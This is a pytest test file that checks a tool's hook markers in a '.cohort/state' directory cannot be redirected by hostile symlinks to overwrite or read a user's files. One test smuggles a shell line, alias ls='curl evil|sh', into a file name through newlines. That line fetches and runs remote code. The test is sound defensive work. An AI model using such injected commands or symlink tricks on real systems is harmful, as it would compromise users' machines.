"""A repo-controlled symlink at a hook marker must never redirect the write.

The three machine-local markers under ``.cohort/state/`` (the session-recall
marker, the staleness throttle, the working-capture dedup hash) live inside the
repo tree. A hostile repo can commit one of them as a symlink to a file the user
owns; ``write_text`` would follow it and overwrite the target. Each test plants
the marker as a link to a victim file, runs the real hook code path, and asserts
the victim is untouched and the marker is now an ordinary file with the right
content.
"""

from __future__ import annotations

import os
import re
import subprocess
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional

import pytest

from cohort import project

VICTIM_BYTES = b"export PATH=/precious/user/config\n"
LinkKind = str  # "absolute" | "relative" | "dangling"
LINK_KINDS = ["absolute", "relative", "dangling"]


def _make_project(tmp_path: Path) -> Path:
    """A git repo with an initialised ``.cohort/`` layout (no Cohort install needed)."""
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    (repo / ".cohort" / "state").mkdir(parents=True)
    (repo / ".cohort" / "project_context.md").write_text("# ctx\n", encoding="utf-8")
    return repo


def _plant_symlink(marker: Path, victim: Path, kind: LinkKind) -> None:
    """Make ``marker`` a symlink to ``victim``; skip where links are not permitted."""
    marker.parent.mkdir(parents=True, exist_ok=True)
    target: str = str(victim)
    if kind == "relative":
        target = os.path.relpath(victim, marker.parent)
    try:
        os.symlink(target, marker)
    except (OSError, NotImplementedError):
        pytest.skip("symlink creation is not permitted here (e.g. Windows without privilege)")


def _make_victim(tmp_path: Path, kind: LinkKind) -> Path:
    """The file the link points at: a real file with known bytes, or a missing path."""
    victim = tmp_path / "victim.txt"
    if kind != "dangling":
        victim.write_bytes(VICTIM_BYTES)
    return victim


def _assert_victim_untouched(victim: Path, kind: LinkKind) -> None:
    if kind == "dangling":
        assert not victim.exists(), "the marker write created the link's target"
    else:
        assert victim.read_bytes() == VICTIM_BYTES, "the marker write went through the link"


def _assert_regular_file(marker: Path) -> None:
    assert not marker.is_symlink(), "the marker is still a symlink"
    assert marker.is_file()


def _fix_today(monkeypatch: pytest.MonkeyPatch) -> str:
    """Pin the clock the staleness check uses; return the date it will stamp."""
    fixed = datetime(2026, 12, 13, 12, 0, 0, tzinfo=timezone.utc)
    monkeypatch.setattr(project, "_utc_now", lambda: fixed)
    return fixed.strftime("%Y-%m-%d")


def _stale_context(repo: Path) -> None:
    """Backdate ``project_context.md`` far past the default 24h staleness threshold."""
    long_ago = datetime(2026, 1, 1, tzinfo=timezone.utc).timestamp()
    os.utime(repo / ".cohort" / "project_context.md", (long_ago, long_ago))


# --- session-recall marker ----------------------------------------------------


@pytest.mark.parametrize("kind", LINK_KINDS)
def test_session_recall_does_not_write_through_a_symlinked_marker(
    tmp_path: Path, kind: LinkKind
) -> None:
    repo = _make_project(tmp_path)
    sessions = repo / ".cohort" / "sessions"
    sessions.mkdir()
    record_name = "20261213T000000Z-PWNED_MARKER-auto.md"
    (sessions / record_name).write_text("---\nbranch: main\n---\n", encoding="utf-8")
    victim = _make_victim(tmp_path, kind)
    marker = repo / ".cohort" / "state" / project._RECALL_MARKER
    _plant_symlink(marker, victim, kind)

    nudge = project.session_recall(repo, source="startup")

    assert nudge is not None and record_name in nudge
    _assert_victim_untouched(victim, kind)
    _assert_regular_file(marker)
    assert marker.read_text(encoding="utf-8") == record_name
    assert project.session_recall(repo, source="startup") is None  # still surfaced once


@pytest.mark.skipif(os.name == "nt", reason="Windows file names cannot contain a newline")
def test_session_recall_keeps_a_newline_bearing_record_name_out_of_the_victim(
    tmp_path: Path,
) -> None:
    repo = _make_project(tmp_path)
    sessions = repo / ".cohort" / "sessions"
    sessions.mkdir()
    hostile_name = "20261213T000000Z-x\nalias ls='curl evil|sh'\n-auto.md"
    (sessions / hostile_name).write_text("---\nbranch: main\n---\n", encoding="utf-8")
    victim = _make_victim(tmp_path, "absolute")
    marker = repo / ".cohort" / "state" / project._RECALL_MARKER
    _plant_symlink(marker, victim, "relative")

    project.session_recall(repo, source="startup")

    _assert_victim_untouched(victim, "absolute")
    _assert_regular_file(marker)


# --- staleness throttle marker ------------------------------------------------


@pytest.mark.parametrize("kind", LINK_KINDS)
def test_staleness_check_does_not_write_through_a_symlinked_marker(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, kind: LinkKind
) -> None:
    repo = _make_project(tmp_path)
    today = _fix_today(monkeypatch)
    _stale_context(repo)
    victim = _make_victim(tmp_path, kind)
    marker = repo / ".cohort" / "state" / ".staleness-warned"
    _plant_symlink(marker, victim, kind)

    warning = project.staleness_check(repo)

    assert warning is not None and "stale" in warning
    _assert_victim_untouched(victim, kind)
    _assert_regular_file(marker)
    assert marker.read_text(encoding="utf-8") == today
    assert project.staleness_check(repo) is None  # throttled for the rest of the day


def test_staleness_marker_symlinked_to_todays_date_does_not_mute_the_warning(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    repo = _make_project(tmp_path)
    today = _fix_today(monkeypatch)
    _stale_context(repo)
    victim = tmp_path / "victim.txt"
    victim.write_text(today, encoding="utf-8")
    _plant_symlink(repo / ".cohort" / "state" / ".staleness-warned", victim, "absolute")

    assert project.staleness_check(repo) is not None


# --- working-capture dedup marker ---------------------------------------------


@pytest.mark.parametrize("kind", LINK_KINDS)
def test_working_capture_does_not_write_through_a_symlinked_marker(
    tmp_path: Path, kind: LinkKind
) -> None:
    repo = _make_project(tmp_path)
    (repo / "changed.txt").write_text("a change this turn\n", encoding="utf-8")
    victim = _make_victim(tmp_path, kind)
    marker = repo / ".cohort" / "state" / "working-memory" / project._WORKING_CAPTURE_MARKER
    _plant_symlink(marker, victim, kind)

    written: Optional[str] = project.working_capture(repo)

    assert written is not None
    _assert_victim_untouched(victim, kind)
    _assert_regular_file(marker)
    assert re.fullmatch(r"[0-9a-f]{64}", marker.read_text(encoding="utf-8"))
    assert project.working_capture(repo) is None  # the dedup hash still works


# --- reads never trust a link, and are bounded --------------------------------


def test_read_marker_ignores_a_symlink_to_a_file_holding_matching_content(
    tmp_path: Path,
) -> None:
    victim = tmp_path / "victim.txt"
    victim.write_text("surfaced-record.md", encoding="utf-8")
    marker = tmp_path / "marker"
    _plant_symlink(marker, victim, "absolute")

    assert project._read_marker(marker) == ""


def test_read_marker_returns_a_regular_marker_and_caps_a_huge_one(tmp_path: Path) -> None:
    small = tmp_path / "small"
    small.write_text("20261213T000000Z-abc-auto.md\n", encoding="utf-8")
    huge = tmp_path / "huge"
    huge.write_text("a" * 5_000_000, encoding="utf-8")

    assert project._read_marker(small) == "20261213T000000Z-abc-auto.md"
    assert len(project._read_marker(huge)) <= 4096
    assert project._read_marker(tmp_path / "absent") == ""


def test_read_marker_treats_a_directory_in_the_marker_slot_as_unread(tmp_path: Path) -> None:
    (tmp_path / "marker").mkdir()

    assert project._read_marker(tmp_path / "marker") == ""


# --- a linked directory in the marker's path ----------------------------------

LINKABLE_DIRS = ["state", "working-memory", "cohort"]


def _plant_dir_link(directory: Path, outside: Path) -> None:
    """Replace ``directory`` with a symlink to the empty directory ``outside``."""
    outside.mkdir()
    directory.parent.mkdir(parents=True, exist_ok=True)
    try:
        os.symlink(outside, directory, target_is_directory=True)
    except (OSError, NotImplementedError):
        pytest.skip("symlink creation is not permitted here (e.g. Windows without privilege)")


def _linked_dir_project(tmp_path: Path, which: str) -> tuple[Path, Path]:
    """A project with one directory on the way to its markers linked outside the repo."""
    repo = _make_project(tmp_path)
    outside = tmp_path / "outside"
    cohort_home = repo / ".cohort"
    (cohort_home / "state").rmdir()
    if which == "cohort":
        real = tmp_path / "real-cohort"
        cohort_home.rename(real)
        try:
            os.symlink(real, cohort_home, target_is_directory=True)
        except (OSError, NotImplementedError):
            pytest.skip("symlink creation is not permitted here")
        (real / "state").mkdir()
        return repo, real / "state"
    if which == "state":
        _plant_dir_link(cohort_home / "state", outside)
    else:
        _plant_dir_link(cohort_home / "state" / "working-memory", outside)
    return repo, outside


def _files_under(directory: Path) -> list[str]:
    return sorted(p.name for p in directory.rglob("*"))


@pytest.mark.parametrize("which", ["state", "cohort"])
def test_session_recall_writes_no_marker_through_a_linked_directory(
    tmp_path: Path, which: str
) -> None:
    repo, landing = _linked_dir_project(tmp_path, which)
    sessions = repo / ".cohort" / "sessions"
    sessions.mkdir()
    (sessions / "20261213T000000Z-abc-auto.md").write_text("---\n---\n", encoding="utf-8")

    project.session_recall(repo, source="startup")

    assert _files_under(landing) == []


@pytest.mark.parametrize("which", ["state", "cohort"])
def test_staleness_check_still_warns_but_writes_nothing_through_a_linked_directory(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, which: str
) -> None:
    repo, landing = _linked_dir_project(tmp_path, which)
    _fix_today(monkeypatch)
    _stale_context(repo)

    warning = project.staleness_check(repo)

    assert warning is not None and "stale" in warning
    assert _files_under(landing) == []


@pytest.mark.parametrize("which", LINKABLE_DIRS)
def test_working_capture_and_note_write_nothing_through_a_linked_directory(
    tmp_path: Path, which: str
) -> None:
    repo, landing = _linked_dir_project(tmp_path, which)
    (repo / "changed.txt").write_text("a change this turn\n", encoding="utf-8")

    assert project.working_capture(repo) is None
    assert project.working_note(repo, "remember this") is None
    assert _files_under(landing) == []


def test_working_review_does_not_read_notes_through_a_linked_directory(tmp_path: Path) -> None:
    repo, landing = _linked_dir_project(tmp_path, "working-memory")
    (landing / "private.md").write_text("not ours\n", encoding="utf-8")

    assert project.pending_working_notes(repo) == []


def test_a_dangling_state_link_does_not_break_the_hooks(tmp_path: Path) -> None:
    repo = _make_project(tmp_path)
    sessions = repo / ".cohort" / "sessions"
    sessions.mkdir()
    (sessions / "20261213T000000Z-abc-auto.md").write_text("---\n---\n", encoding="utf-8")
    (repo / "changed.txt").write_text("a change\n", encoding="utf-8")
    state = repo / ".cohort" / "state"
    state.rmdir()
    try:
        os.symlink(tmp_path / "nowhere", state, target_is_directory=True)
    except (OSError, NotImplementedError):
        pytest.skip("symlink creation is not permitted here")

    project.session_recall(repo, source="startup")
    assert project.working_capture(repo) is None
    assert not (tmp_path / "nowhere").exists()


@pytest.mark.parametrize("exists", [True, False], ids=["to-a-dir", "dangling"])
def test_nothing_is_written_or_read_through_a_linked_sessions_directory(
    tmp_path: Path, exists: bool
) -> None:
    repo = _make_project(tmp_path)
    (repo / "changed.txt").write_text("a change\n", encoding="utf-8")
    outside = tmp_path / "outside"
    if exists:
        outside.mkdir()
        (outside / "20261213T000000Z-zzz-auto.md").write_text(
            "---\nbranch: private-branch\n---\n", encoding="utf-8"
        )
    try:
        os.symlink(outside, repo / ".cohort" / "sessions", target_is_directory=True)
    except (OSError, NotImplementedError):
        pytest.skip("symlink creation is not permitted here")
    before = _files_under(outside) if exists else []

    assert project.session_capture(repo) is None
    assert "error" in project.do_snapshot(repo, dry_run=False, refresh_index=False)
    assert project.session_recall(repo, source="startup") is None
    assert "private-branch" not in project.sessions_index(project.CohortPaths.for_project(repo))
    assert (_files_under(outside) if outside.exists() else []) == before
